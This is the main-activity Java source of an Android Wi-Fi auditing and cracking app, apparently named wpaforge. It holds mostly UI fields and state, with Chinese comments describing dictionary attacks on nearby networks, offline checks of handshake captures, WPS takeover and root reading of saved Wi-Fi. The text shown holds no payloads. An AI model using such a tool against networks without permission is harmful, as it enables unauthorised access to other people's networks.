package io.github.wlmosv_png.wpaforge;

import android.Manifest;
import android.animation.ObjectAnimator;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.content.Context;
import android.content.pm.PackageManager;
import android.graphics.Canvas;
import android.graphics.Paint;
import android.graphics.RectF;
import android.graphics.Color;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.text.TextUtils;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.EditText;
import android.widget.HorizontalScrollView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.FrameLayout;
import android.widget.ImageView;
import android.widget.Toast;

import java.io.File;
import java.util.ArrayList;
import java.util.List;

import io.github.wlmosv_png.wpaforge.audit.AuditEngine;
import io.github.wlmosv_png.wpaforge.ui.DictIcons;
import io.github.wlmosv_png.wpaforge.audit.Candidate;
import io.github.wlmosv_png.wpaforge.audit.DictGenerator;
import io.github.wlmosv_png.wpaforge.audit.RootProber;
import io.github.wlmosv_png.wpaforge.audit.HistStore;
import io.github.wlmosv_png.wpaforge.audit.SavedWifiReader;
import io.github.wlmosv_png.wpaforge.audit.SmartSorter;
import io.github.wlmosv_png.wpaforge.audit.TaskQueue;
import io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder;
import io.github.wlmosv_png.wpaforge.core.NetRecord;
import io.github.wlmosv_png.wpaforge.scan.ChannelAnalyzer;
import io.github.wlmosv_png.wpaforge.scan.ScanDetail;
import io.github.wlmosv_png.wpaforge.scan.Scanner;
import io.github.wlmosv_png.wpaforge.scan.SsidGroup;
import io.github.wlmosv_png.wpaforge.ui.ChannelBars;
import io.github.wlmosv_png.wpaforge.ui.RadarSweep;
import io.github.wlmosv_png.wpaforge.ui.AmberTheme;
import io.github.wlmosv_png.wpaforge.ui.AuthorCard;
import io.github.wlmosv_png.wpaforge.ui.NetDialog;
import io.github.wlmosv_png.wpaforge.ui.StagedProgress;

/**
 * 主界面。四个页签：观测 / 审计 / 试连 / 设置。
 * 全部代码构建，不带 XML 布局资源，视觉上与原版形态完全分离。
 */
public class MainActivity extends Activity {

    // 配色：琥珀主色 + 近黑背景，与常见的蓝紫渐变彻底分开。
    //
    // Obsidian Amber 重构：数值统一收敛到 ui/AmberTheme，这里只保留**字段名**，
    // 于是其它页面的引用一处都不用改，而三档表面（页面 / 卡片 / 凹陷）
    // 从此只有一个出处。语义色（成功 / 错误）保持原色相，只是统一了同色系暗底。
    private static final int BG        = AmberTheme.BG;
    private static final int SURFACE   = AmberTheme.CARD;
    private static final int ACCENT    = AmberTheme.ACCENT;
    private static final int TEXT      = AmberTheme.TEXT;
    private static final int TEXT_DIM  = AmberTheme.TEXT_DIM;
    private static final int DANGER    = AmberTheme.DANGER;
    private static final int OK_GREEN  = AmberTheme.OK;

    /* ---------- 按钮色板（只有这四档，别再加第五种） ---------- */
    /** 次操作底：暗面，比 SURFACE 亮一点点，够区分但不抢眼 */
    private static final int BTN_2ND_BG   = AmberTheme.BTN_2ND_BG;
    /** 次操作描边：极淡的白，靠它把暗底从背景里托起来 */
    private static final int BTN_2ND_EDGE = AmberTheme.BTN_2ND_EDGE;
    /** 主操作文字色（琥珀底上必须用深色，白字对比度不够） */
    private static final int ON_ACCENT    = AmberTheme.ON_ACCENT;
    /** 凹陷面（日志区等）：比页面还暗，形成「凹进去」的层次 */
    private static final int SUNKEN       = AmberTheme.SUNKEN;
    /** 卡片描边 */
    private static final int CARD_EDGE    = AmberTheme.EDGE;

    private LinearLayout root;
    private LinearLayout content;          // 外层（竖直排列 4 个 page）
    private LinearLayout pageObserve;      // 观测页容器（建一次）
    private LinearLayout pageAudit;
    private LinearLayout pageConnect;
    private LinearLayout pageSettings;
    private boolean[] pageBuilt = new boolean[6];   // 是否已构建过（6 页签）
    private TextView tabObserve, tabAudit, tabConnect, tabWps, tabExploit, tabSettings;

    private Scanner scanner;
    private final Handler ui = new Handler(Looper.getMainLooper());

    // 观测页组件
    private RadarSweep radar;
    /** 信号分布板：五档统计 + 最强若干台的横向条（不再用单调柱状图）。 */
    private LinearLayout signalBoard;
    /** 雷达卡下面的「关键数字」行（每次扫描后重填） */
    private LinearLayout radarStatsBox;
    /**
     * 雷达卡头部：**一行纯状态文字** —— 只说「什么时候扫的」。
     *
     * <p>演进过程（用户三次明确意见，别再往回改）：
     * ① 带底框的按钮 →「不好那个按钮了，文字可以保留」；
     * ② 整行可点 + 「轻点刷新」+ 倒计时 →「不用点击更新了，就显示啥时候扫描的就行了」。
     * 所以现在是**不可点**的纯信息行：扫描由后台轮询自己维持，
     * 用户不需要（也不应该）去操心系统那 30 秒的频率限制。
     */
    private TextView radarStatus;
    /** 上次扫描的 BSSID 集合，用来算「新增 / 消失」 */
    private java.util.List<String> lastBssids;
    private io.github.wlmosv_png.wpaforge.scan.ScanDiff.Result lastDiff;
    /** 1 秒一跳的文案刷新（只有观测页在前台时才跑） */
    private final Runnable statusTick = new Runnable() {
        @Override public void run() {
            if (currentTab == 0) updateRadarStatus();
            ui.postDelayed(this, 1000);
        }
    };
    private ChannelBars channelBars;
    private LinearLayout netList;
    /** 观测页的已存 WiFi 卡片；缓存上次结果，不重复读 root */
    private TextView savedWifiCard;
    private int savedWifiTotal = -1;
    private int savedWifiWeak = -1;
    private TextView observeNotice;
    /** 扫描器最近一次报上来的原因（只作参考，显示与否由真实状态决定）。 */
    private String lastScanNotice = null;
    private boolean lastScanNoticeIsError = false;
    /**
     * 破解页自己的提示条（WiFi 未开等）。
     *
     * <h3>为什么要与 observeNotice 分开</h3>
     * 原来两页**共用同一个字段**：观测页构造一次、破解页又构造一次并覆盖字段，
     * 各自 addView 到自己的页面。后果有两条（2026-11-02 用户截图）：
     * <ul>
     *   <li>字段最终指向破解页那个 → 观测页的提示条**永远不显示**
     *       （扫描不到网时用户看不到任何原因）；</li>
     *   <li>Scanner 写的「WiFi 未开启」被投到**破解页**上，而且用户后来
     *       打开 WiFi 也**不会消失** —— 变成一条残留的假状态。</li>
     * </ul>
     * 现在拆成两个独立控件，各管各的。
     */
    /** 信道建议卡（观测页，信道占用图下方） */
    private TextView adviceCard;
    private List<NetRecord> lastRecords = new ArrayList<>();

    // 审计页组件
    private TextView dictStatus;
    /** 设置页的模式说明卡片（切模式后要刷新） */
    private TextView modeInfo;
    /** 设置页里的“当前模式能不能用”小字 */
    private TextView modeReadyLabel;
    /** 离线校验是否在跑（同一时间只允许一条） */
    private boolean offlineBusy = false;
    private List<Candidate> currentDict;

    // ================= 审计工作台（1.9.44） =================
    /** 五步工作流状态机：谁该做、能不能开始、用哪本字典，全在它里面。 */
    private final io.github.wlmosv_png.wpaforge.audit.AuditWorkflow workbench =
            new io.github.wlmosv_png.wpaforge.audit.AuditWorkflow();
    /** 已导入的材料条目（按文件顺序）。 */
    private java.util.List<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry> offEntries;
    /** 哪些材料条目被展开看详情。 */
    private final java.util.Set<Integer> diagOpen = new java.util.HashSet<Integer>();
    /** 顶部状态条 / 现状 / ①材料摘要 / ①材料列表 / ②字典 / ③执行 的容器。 */
    private LinearLayout auditFlowStrip, auditOverviewBox, auditMatBox, auditDiagBox,
            auditDictBox, auditRunBox, auditChanStrip, auditRecBox, strengthRecBox;
    /** 四步状态条的跳转锚点卡片。 */
    private final View[] auditStepCards = new View[4];
    /** 材料主按钮（导入 / 更换）、清除材料、开始、停止、按材料 SSID 派生。 */
    private Button auditImportBtn, auditClearMatBtn, auditStartBtn, auditStopBtn, auditDeriveMat;
    /** 字典卡：空字典时的直达入口 / 「更换字典」（没字典时隐藏）。 */
    private LinearLayout auditDictEmptyCta;
    private Button auditChangeDictBtn;
    private TextView auditBlocker;
    /** 运行中的进度条（条数 / 百分比 / 已用 / 速率）。 */
    private io.github.wlmosv_png.wpaforge.ui.ThinProgress auditProgress;
    /**
     * 当前字典的**代际**：每次成功替换字典就 +1。
     *
     * <p>用来作废"更早发出的异步请求"（派生 / 加载 / 从快照恢复都是后台线程 +
     * ui.post）。没有它，最终生效的字典取决于线程完成顺序，而不是用户最后一次操作。
     */
    private long dictEpoch = 0;
    /**
     * 派生进行中标志（2026-12-04）。
     *
     * <p>旧实现没有这个守卫：连点两次「按目标派生」会起两条线程，
     * 各自 purgeSameGroup + 截断写同一路径 → 落盘文件可能比界面显示的条数短，
     * 且后完成的旧请求会覆盖新请求（"最后完成者胜"而非"最后点击者胜"）。
     */
    private boolean deriving = false;
    /** 上次的结果记录在盘上但解不开（要和"没跑过"分开说）。 */
    private boolean verdictLoadFailed = false;
    /** 运行中痕迹提示块（③ 卡内）。 */
    private LinearLayout auditInflightBox;
    /** 取值：材料名（开跑那一刻固定），结果卡只认它，不再读任何可变字段。 */
    private String frozenMaterialName = "";
    /** 离线引擎最后上报的已处理条数（看门狗强制解锁时写结果用）。 */
    private long offlineLastTested = 0L;
    /** 当前查看的运行记录频道。 */
    private io.github.wlmosv_png.wpaforge.audit.RunLog.Op logChannel =
            io.github.wlmosv_png.wpaforge.audit.RunLog.Op.OFFLINE;
    /** 上次字典恢复失败的说明（空 = 没问题）。 */
    private String dictRestoreNote = "";
    /** 「按材料 SSID 派生」当前指向的 SSID。 */
    private String auditMaterialSsid = "";
    /**
     * 步骤 ② 最多画多少张材料卡。
     *
     * <p>22000 上限 4 MB，一行不到 100 字节 —— 一份完整抓包文件里完全可能有
     * 上万条握手。逐条建 View 会直接卡死界面（实测：这是最容易忽略的一处
     * 「数据量决定渲染量」）。所以只画前 {@value} 张，其余给一个入口。
     */
    private static final int MAX_DIAG_CARDS = 40;
    /** 选条目对话框最多列多少条（同样是为了不把界面拖死）。 */
    private static final int MAX_PICK_ITEMS = 200;

    // ================= 离线校验 / 运行记录（1.9.43） =================
    /** 结构化运行记录：离线与口令强度两个频道互不干扰。 */
    private final io.github.wlmosv_png.wpaforge.audit.RunLog runLog =
            new io.github.wlmosv_png.wpaforge.audit.RunLog();
    /** 最近一次离线校验结果（页面切换 / 应用重开后仍在）。 */
    private io.github.wlmosv_png.wpaforge.audit.OfflineVerdict lastVerdict =
            io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.none();
    /** 正在跑的引擎；null = 没在跑。停止按钮靠它。 */
    private io.github.wlmosv_png.wpaforge.audit.AuditEngine runningEngine;
    /** 结果卡容器。 */
    private LinearLayout offResult;
    /** 当前选中材料的诊断报告（详情弹窗用）。 */
    private io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.Report lastReport;
    /** 当前选中材料（「按此目标派生」用）。 */
    private io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry lastEntry;
    /** 离线日志滚动容器（判断是否该自动滚底）。 */
    private ScrollView auditLogScroll;
    /** 口令强度评估自己的记录区（与离线校验彻底分开）。 */
    private ScrollView strengthLogScroll;
    /** 「导入材料」按钮（busy 时弱化，不再兼任停止按钮）。 */
    private Button offPick;
    private String currentDictName = "";
    /**
     * 当前字典的**来源代码**（不是显示文案，避免中英切换后比较失效）。
     * 用途只有一个：字典来源弹窗里把"现在用的是哪个"标出来，
     * 以及破解页那行显示成「当前字典: 画像派生 · 53 条」。
     */
    private String currentDictSource = "";
    private static final String SRC_PROFILE = "profile";
    private static final String SRC_GENERIC = "generic";
    private static final String SRC_FILE = "file";
    /** 通用生成器的条数是确定的，算一次就缓存 */
    private int genericDictCount = 0;
    /**
     * 当前字典里**本目标已经跑过**的条数（-1 = 还没算）。
     * 它必须显示在界面上，不能只写日志 —— 用户不看日志的话，
     * 看到"3000 条的字典只跑了 1200 条"只会以为程序坏了。
     */
    private int currentDictSkipped = -1;
    private AuditEngine engine;

    /**
     * 破解页的执行模式（第一批补齐：单本 vs 多字典计划）。
     *
     * <p>{@code usePlanMode == false} 是既有单字典模式：从字典来源里挑一本，
     * 跑完即停。{@code usePlanMode == true} 是多字典计划模式：不逐本选字典，
     * 而是直接用字典管理页建好的计划，启动后按顺序自动接力。
     *
     * <p>这是**纯界面状态**，不进判定链、不改任何账本/游标语义。真正执行时，
     * 服务端仍由既有的 {@code CrackService.loadPlanForRun} 按计划文件接管 ——
     * 这里只负责「让用户能明确选到计划、并把目标对齐到计划」。
     */
    private boolean usePlanMode = false;
    /** 当前选中的计划快照（仅用于界面显示与启动对齐，不参与判定）。 */
    private io.github.wlmosv_png.wpaforge.audit.DictPlan selectedPlan = null;
    /**
     * 本次界面会话里，用户是否**亲手点选过**目标（1.9.99）。
     *
     * <p>用途只有一个：防止「队列里别的目标的旧暂停任务」把用户刚选的新目标顶掉。
     * 不参与判定、不落盘；进程重建后归 false —— 那时以队列任务为准才是对的。
     */
    private boolean userPickedTargetThisSession = false;
    /** 结算卡当前对应哪条任务（多字典接力切换时用它判断卡是否已过期）。 */
    private String resultCardTaskId = "";
    /** 字典续命：本次要继承的起始 offset（0 = 从头跑）。 */
    private int pendingResumeOffset = 0;
    /** 本次字典的内容 SHA-256（入队时写进任务，供下次续命识别）。 */
    private String pendingDictSha = "";

    // 试连页组件
/** 明文备份清理行（只在备份存在时创建）。 */
    private Button plainBakBtn;
    /** 设置页「破解设置」组里的派生预算行（文字随当前值刷新） */
    private Button languageBtn;
    private ScrollView mainScroll;
    /** 上一次显示的页签下标（用于「切页才回顶部」判定）。 */
    private int lastShownTab = -1;
    private TextView connectModeView;
    private TextView connectEmptyHint;
    private TextView connectDictView;
    /* 2026-12-03（P1-7 死代码治理）：删掉 smartSortEnabled / targetDictEnabled。
     *
     * 审计实测：这两个字段声明处就 = false，**全仓再无任何赋值点**；
     * 对应的两个开关 UI 早在 e639cbc 就被移除（buildConnectPage 里把
     * smartToggle / targetDictToggle 显式置 null），updateSmartToggle() /
     * updateTargetDictToggle() 从未被调用。
     *
     * 后果：enqueue(..., false, false, ...) 恒成立 →
     * Task.useTargetDict / useSmartSort 恒 false → CrackService 两个分支永不执行。
     * 也就是说「智能排序」「执行期目标派生」在生产路径上**从来没生效过**。
     *
     * 处置（按任务书要求「不要直接恢复智能排序」）：
     *   · 删字段 + 删两个死方法 + 删两行永不打印的日志；
     *   · enqueue 的实参改成字面量 false 并注明原因（比留一个恒 false 的字段诚实）；
     *   · Task 上的两个字段**保留** —— 老任务的 JSON 里可能写着 true，
     *     那是它们唯一的执行路径，删掉会让老任务静默改变行为。 */
    private Button startBtn;
    private Button pauseBtn;
    private Button stopBtn;
    private io.github.wlmosv_png.wpaforge.ui.StagedProgress connectProgress;

    /* ─────────── Obsidian Amber 重构新增的展示位 ───────────
     * 全部只是「往哪里写」，数据一律来自原有的业务回调与字段：
     *   · 目标 / 字典 / 通道  → 原有的 updateTargetLabel / updateConnectDict / updateConnectMode
     *   · 已完成 / 总数 / 完成度 / 速率 / 剩余
     *                        → onProgress(tested, total, rate, etaMs) 里**原样**传进来的值
     *   · 当前状态           → 队列里任务的真实 state + 服务是否在跑
     * 这里不计算任何业务数字，也不新增状态位。
     */
    private TextView netMetaView;        /** 网络卡第二层：信号 · 信道 · 频段 */
    /**
     * 网络卡第三层：AP 的 BSSID（1.9.100）。
     *
     * <p>为什么必须有：现场两个 AP 都叫「2.4G-3」（92:93:7D:45:DC:EF /
     * 6A:93:7D:41:CC:3B）。只显示 SSID 时，用户看不出这条任务是哪一个 ——
     * 而破解、已试记录、计划文件全都按 targetKey 区分，两者是**两套独立进度**。
     */
    private TextView netBssidView;
    private TextView netSecChip;         /** 安全类型胶囊 */
    private TextView statHitView;        /** 已确认成功（SUCCESS / DIRECT） */
    private TextView statWrongView;      /** 已证实错误（AUTH_FAIL / DIRECT） */
    /** 未命中（1.9.68：连接未完成/无证据/网络级/疑似 全部合并到这一格）。 */
    private TextView statMissView;
    /** 环境异常（单列；只有它才是用户需要处理的问题）。 */
    private TextView statEnvView;
    /** 计划与「本次跳过」一行（无计划、无跳过时隐藏；不占用统计语义）。 */
    private TextView planLineView;
    /** 运行参数层（目标 / 模式 / 过滤 / 本次待执行）—— 与计划行分开，避免混排。 */
    private TextView runMetaView;
    /** 已执行 / 总数 一行（进度层，不与结果统计混排）。 */
    private TextView countsLineView;

    /** 阶段说明行（2026-11-21 UI 专项）—— 只显示已有事实，不预测。 */
    private TextView phaseHintView;
    private TextView statPctView;        /** 完成度（大数字） */
    /**
     * 统计行 / 速率行。
     *
     * <p>提升为成员是为了**空闲时整行收起**（2026-11-02 用户截图）：
     * 没跑过任何东西时，四列「—」和「速率 待测 / 剩余 待估」全是占位噪声，
     * 卡片被撑得很高、中间大片留白，看着不精致。
     */
    private LinearLayout statRowView;
    /** 未确定细分独立信息区（1.9.65）—— 与主统计分开，避免数字格被副标题挤压。 */
    private TextView breakdownView;
    /** 合计核对行：四项核心之和（让用户能自己验证统计一致）。 */
    private TextView statSumView;
    private LinearLayout footRowView;
    private TextView statRateView;       /** 速率（条/分，来自同一次回调） */
    private TextView statEtaView;        /** 剩余时间（来自同一次回调） */
    /** 当前状态文字（22sp）。 */
    private TextView stateBig;
    /** 当前状态图标（Canvas 自绘，与文字同高、同色）。 */
    private ImageView stateIconView;
    private TextView actionsHint;        /** 底部可用性说明 */
    private LinearLayout progressCard;   /** 任务进度卡 */
    private LinearLayout eventCard;      /** 状态与事件卡 */
    private LinearLayout actionsCard;    /** 底部操作卡 */
    /** 最近一次任务结论（只由 onTaskDone 写入，仅用于显示，不参与任何判定）。 */
    /**
     * **最近一条候选的裁决结论**（2026-11-21 UI 专项）。
     *
     * <p>只用于让状态行显示得更细：后端本来就会把这个 Verdict 交给
     * {@code onAttemptResult}，这里只是把它记下来给 UI 用。
     * **不参与任何判定、不改变任何业务行为。**
     */
    private volatile io.github.wlmosv_png.wpaforge.audit.CrackEngine.Verdict lastCrackVerdict;
    /**
     * 最近一条结论的**证据等级**（2026-11-21）。
     *
     * <p>没有它就无法区分「AUTH_FAIL + DIRECT（已证实）」与
     * 「AUTH_FAIL + INFERRED（推断）」—— 界面上会把后者也说成「已证实错误」。
     */
    private volatile io.github.wlmosv_png.wpaforge.audit.EvidenceGrade.Level lastCrackGrade;
    /**
     * 最近一条结论的**机器可读原因码**（2026-11-22）。
     *
     * <p>没有它就无法区分 `netid-conflict`（目标已连上但归因存疑）
     * 与 `no-evidence`（什么都没观察到）—— 两者在 UI 上会显示成同一个
     * 「无法判断」，但用户该做的事完全不同。
     */
    private volatile String lastCrackReason;
    /** 最近一条尝试的 attemptId（详情行展示；来自后端 Attempt.attemptId）。 */
    private volatile String lastAttemptId = "";
    /** 最近一条结论的确认来源（Attempt.confirmedBy；空=未记录）。 */
    private volatile String lastCrackSource = "";

    private String lastOutcomeLabel = "";
    private int lastOutcomeColor = TEXT_DIM;
    private TextView connectTargetView;

    // ── 方案 A（驾驶舱）新增：候选窗口 / 命中卡片 / 日志分级 ──
    /** 最近几条候选（正在试 + 上两条） */
    private final io.github.wlmosv_png.wpaforge.ui.CandidateTicker candTicker =
            new io.github.wlmosv_png.wpaforge.ui.CandidateTicker(3);
    private TextView candLabel;
    /** 当前候选（带「顶上来 / 消散」动效）。 */
    private io.github.wlmosv_png.wpaforge.ui.CandidateRoll candRoll;
    private TextView candPrev;
    private LinearLayout candBox;
    /** 命中卡片：产品的巅峰时刻，值得单独一块 */
    private LinearLayout hitCard;

    /* ── 结算卡：跑完之后给出的"结论"，不是一个空状态 ──────────────
     * 破解的常态结果是"没中"。工具的**常态状态**没做好，用户就会觉得是坏的。
     * 所以跑完不再只把状态改成"已结束"，而是换一张有结论、有解释、有下一步的卡。 */
    private LinearLayout resultCard;
    private TextView resultTitle, resultSub, resultWhy;
    private LinearLayout resultActions;
    /** 收尾中：候选跑完了但服务还在恢复临时网络配置 —— 别让界面停在"运行中 100%" */
    private boolean finishingNow = false;
    private TextView finishNote;
    private long finishingStartedAt = 0L;
    /** 服务在收尾结束时给的结论（例：已恢复 : OK），显示在结算卡上 */
    private String lastRestoreSummary = "";

    /* ── 恢复状态区（1.9.28）─────────────────────────────────────────
     * 为什么必须有：以前恢复记录完全不可见 —— 用户唯一的动作是“再点一次开始”，
     * 而闸门会一直把他挡在外面（真实故障：一条 VERIFY 失败的记录锁了整整一下午）。
     */
    private LinearLayout restoreCard;
    private TextView restoreSummary;
    private LinearLayout restoreList;

    /**
     * 收尾计时。
     *
     * <p>为什么必须做：收尾里有一段 `ConfigRestorer.waitConnected(ssid, 15000)`
     * —— 要把用户原来的网络写回去、并**轮询最多 15 秒**等它连上。
     * 旧版这段时间界面只有一句"收尾中"，用户不知道在等什么、还要等多久，
     * 进度条还在放流动效 → 看起来就是卡死。
     */
    private final Runnable finishingTick = new Runnable() {
        @Override
        public void run() {
            if (!finishingNow) {
                if (finishNote != null) finishNote.setVisibility(View.GONE);
                return;
            }
            long sec = Math.max(0, (System.currentTimeMillis() - finishingStartedAt) / 1000);
            if (finishNote != null) {
                finishNote.setVisibility(View.VISIBLE);
                finishNote.setText(sec <= 16L
                        ? L.s("破解已经跑完 ✓ 现在把你原来连的那个网写回去，最长等 15 秒"
                                      + "（已等 " + sec + " 秒）",
                              "Cracking is done \u2713 currently restoring the network you were "
                                      + "on before (up to 15s, " + sec + "s elapsed)")
                        : L.s("还在写回原来的网络 · 已等 " + sec + " 秒（超过预期的 15 秒，"
                                      + "细节见攻击流）",
                              "Still restoring the previous network \u00b7 " + sec
                                      + "s (past the 15s estimate, see the stream)"));
            }
            ui.postDelayed(this, 500L);
        }
    };
    private TextView hitPw;
    private TextView hitMeta;
    /** 日志全量（含被筛掉的）；streamBuffer 只是它的「可见视图」 */
    private final java.util.List<LogLine> streamLines = new java.util.ArrayList<>();
    /**
     * 上一次输出过「说明行」的结论键（P1b）。
     *
     * <p>逐条候选的说明（例如「本次没连上目标，但没有证据证明这条密码错了」）
     * 在同一类结论连续出现时毫无新意，只重复刷屏。同一键只说明一次，
     * 直到结论类型变化。
     */
    private String lastWhyKey = null;
    /** 最近一次实时分布（来自 onTally，只用于显示）。 */
    private int lastTallyConfirmed = 0;
    private int lastTallyInconclusive = 0;
    private int lastTallyNetAuthFail = 0;
    /** 环境错误条数（来自 onTallyFull，只用于显示）。 */
    private int lastTallyEnvErrors = 0;
    /** 已执行条数（不含命中与环境错误）。 */
    private int lastTallyExecuted = 0;
    /** 命中条数（0 或 1）。 */
    private int lastTallyHit = 0;
    /** 疑似密码错误（有失败证据但归因不足，未持久化）。 */
    private int lastTallySuspected = 0;
    /** 连接未完成（超时 / 未收敛 / 终止无归因 / 中断）。 */
    private int lastTallyNotFinished = 0;
    /** 无法判断（UNKNOWN 且非环境原因）。 */
    private int lastTallyUndecided = 0;
    /** true = 只看关键（里程碑 + 失败原因），默认开 */
    /**
     * 日志级别：true = 只看关键，false = 全部。
     *
     * <p>默认改成「全部」—— 关键级别会把逐条候选的结果藏起来，
     * 用户看到的是"跑了半天什么都没发生"。全部视图里每条候选一行，
     * 至少能看出"程序在动、这条不对"。
     */
    private boolean streamKeyOnly = false;
    /** 攻击流详情模式：显示 attempt/verdict/grade/reason 等可追溯字段。 */
    private boolean streamDetailMode = false;
    private TextView chipKey;
    private TextView chipAll;
    private TextView chipDetail;
    private int lastTested = 0, lastTotal = 0;
    /** 当前候选在字典里的位置（1 起）—— 脱敏后靠它把日志对回字典 */
    private int curCandIndex = 0;
    private TextView connectStatsView;
    private TextView connectStreamView;
    /** 候选流折叠：头部、箭头、行数、布局参数 */
    private LinearLayout flowHeader;
    /** 攻击流折叠箭头（Canvas 矢量，与标题同高）。 */
    private ImageView flowChevron;
    private TextView flowLabel;
    private TextView flowCount;
    private TextView flowClear;
    /** 日志区的滚动容器：可滚动 + 自动跟随 */
    private android.widget.ScrollView streamScroll;
    /** 日志区的外层容器（FrameLayout）。高度控制在这里 ——
     *  streamScroll 在里面是 MATCH_PARENT，不直接设 params。
     *  直接给 streamScroll 设 LinearLayout 的 params 会在 FrameLayout
     *  测量时抛 ClassCastException。 */
    private android.widget.FrameLayout streamWrapView;
    /** 是否自动跟随到底部（用户上滑后关闭） */
    private boolean streamAutoScroll = true;
    /** 日志区的「回到最新」浮标：用户上滑看历史时出现 */
    private TextView jumpLatestBtn;
    private LinearLayout.LayoutParams streamParams;
    /**
     * 日志区是否折叠。**默认折叠**（UI 第二轮）。
     *
     * <p>用户反馈：日志区占的空间太多，核心状态反而不突出。默认只留
     * 四五行最新事件，想看历史点标题展开 —— 原始证据一条都没删
     * （{@code streamLines} 全量保留、文件日志逐条落盘）。
     */
    private boolean streamCollapsed = true;
    /** 折叠态日志窗高度（dp）。约 4~5 行，且**可内部滚动**。 */
    private static final int STREAM_COLLAPSED_DP = 132;
    /** 展开态日志窗高度（dp）。 */
    private static final int STREAM_EXPANDED_DP = 320;
    private RootProber rootProber;
    private volatile boolean rootProberRunning = false;
    private NetRecord targetNet;
    /**
     * 目标状态（2026-12-05 破解页整改）—— **唯一来源**。
     *
     * <p>{@link #targetNet} 保留为「当前选择的目标」缓存，但它不再是权威：
     * 任何需要「当前目标是什么」的地方都必须读 {@link #targetState}，
     * 因为只有它区分「上次记忆」「本次选择」「任务绑定」三种语义。
     *
     * <p>这是审计 P0-D1 的根治：以前破解页读 {@code targetNet}（null），
     * 字典面板读 {@code Prefs.targetLabel}（B210），同屏两个答案。
     */
    private io.github.wlmosv_png.wpaforge.audit.TargetState targetState =
            io.github.wlmosv_png.wpaforge.audit.TargetState.none();
    /** 设置页两个连接开关（状态直接写在按钮文案上） */
    private Button connPinBtn, connRotBtn;
    private Button wpsPauseBtn, wpsPauseSecBtn;
    /** 设置页「保活状态」卡片 */
    private TextView keepAliveLabel;
    private Thread connectThread;

    // 服务绑定
    private CrackService crackService;
    private boolean serviceBound = false;
    private final java.util.List<TaskQueue.Task> queueCache = new java.util.ArrayList<>();
    /** 当前用作字典的文件路径（空表示用内置生成器） */
    private String currentDictPath = "";
    /**
     * 字典条数的**显示值**。
     *
     * <p>为什么单独存一个：回前台时界面可能只从任务里拿得到「名字 + 条数」
     * （候选列表要读盘、可能几 MB），没必要为了显示一个数字先卡住界面。
     * 列表补齐后会覆盖它。
     */
    private int dictSizeShown = 0;
    /** 是否正在后台补齐候选列表（防止重复触发读盘）。 */
    private boolean dictReloading = false;
    private LinearLayout queueBox;
    /** 设置页里的权限状态行（授权后要刷新） */
    private TextView permLabel;
    /** 「去系统设置里允许」按钮；权限齐全时隐藏 */
    private Button permFixBtn;


    private int currentTab = 0;
    private float dp;
    /** 列表里的小字档（BSSID / 等级 / 胶囊）：比正文再小一档。 */
    private static final float FS_TINY = 10f;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        L.init(this);
        dp = getResources().getDisplayMetrics().density;
        applyEdgeToEdge();
        buildUi();
        // 旧版单一计划文件 → 按目标分文件（一次性，幂等，不删旧文件）。
        // 放在这里是为了：只开破解页（没进字典管理）时也能看到迁移后的计划。
        try { io.github.wlmosv_png.wpaforge.audit.DictPlan.migrateLegacy(this); }
        catch (Throwable ignored) {}
        requestPermsIfNeeded();
        /* ---- 1.9.103：接管模式的崩溃兜底 ----
         *
         * 若上次进程在「已停网、还没恢复」的瞬间被杀，磁盘上会留着标记。
         * 这里**在任何页面构建之前**就把 Wi-Fi 开回来 ——
         * 绝不能让用户拿到一台自己不会连网的手机。
         */
        try {
            wpsTakeoverEnabled = Prefs.wpsTakeover(this);
            if (io.github.wlmosv_png.wpaforge.wps.WpsNative.hasPendingRestore(this)) {
                new Thread(() -> {
                    io.github.wlmosv_png.wpaforge.wps.WpsNative.recoverIfNeeded(
                            getApplicationContext());
                }, "wps-net-recover").start();
            }
        } catch (Throwable ignored) {
        }
        scanner = new Scanner(this, scanListener);
        bindCrackService();
        requestNotifPermission();
        if (Prefs.pinEnabled(this)) setupPinGate();
    }

    /**
     * 把窗口模型钉死：**内容延伸到状态栏之下，由我们自己按 inset 让位**。
     *
     * <h3>为什么必须主动声明，而不是读 ROM 的现状</h3>
     * 同一份布局在两类机器上量的是两回事：
     * <pre>
     *   非 edge-to-edge：窗口自状态栏下沿起 → 顶部内边距应只留「间隙」
     *   edge-to-edge   ：窗口自屏幕顶起   → 顶部内边距应是「状态栏高 + 间隙」
     * </pre>
     * 本机实测为非 edge-to-edge（{@code overrideNonDecorFrame=[0,120][1080,2328]}），
     * 别的 ROM 可能强制 edge-to-edge，而个别 ROM 在非 edge-to-edge 下**仍会报出
     * 状态栏高度的 inset** —— 那时 `inset + 间隙` 会把状态栏高度算两遍。
     * 与其猜 ROM 属于哪一类，不如自己声明：声明之后 inset 的含义唯一。
     *
     * <p>只影响窗口与系统栏的关系，不改任何内容布局 —— 内容仍由 header 的
     * 内边距让位（见 buildUi 里读 insets 的那段）。
     */
    private void applyEdgeToEdge() {
        try {
            if (android.os.Build.VERSION.SDK_INT >= 30) {
                getWindow().setDecorFitsSystemWindows(false);
            } else {
                getWindow().getDecorView().setSystemUiVisibility(
                        android.view.View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                                | android.view.View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN);
            }
        } catch (Throwable ignored) {
            // 声明失败就退回原行为：header 的兜底内边距仍然管用，不会重叠。
        }
    }

    /** 标题控件（用于按字体度量补偿视觉间隙）。 */
    private TextView headerTitle;

    /**
     * 标题**字形的视觉顶部**到状态栏下沿的目标间距（dp）。
     *
     * <p>这是**视觉值**，不是 padding 值：{@link #headerTopPaddingPx(int)} 会减去
     * 字体 ascent 到字形的固有偏差，因此不同字号/字体/缩放下看到的间距一致。
     * 想松想紧只改这一处。
     */
    private static final int HEADER_GAP_DP = 8;

    /**
     * 把「视觉间距」换算成 header 需要的实际 top padding。
     *
     * <h3>为什么不能直接拿 gap 当 padding（1.9.69 真机实测）</h3>
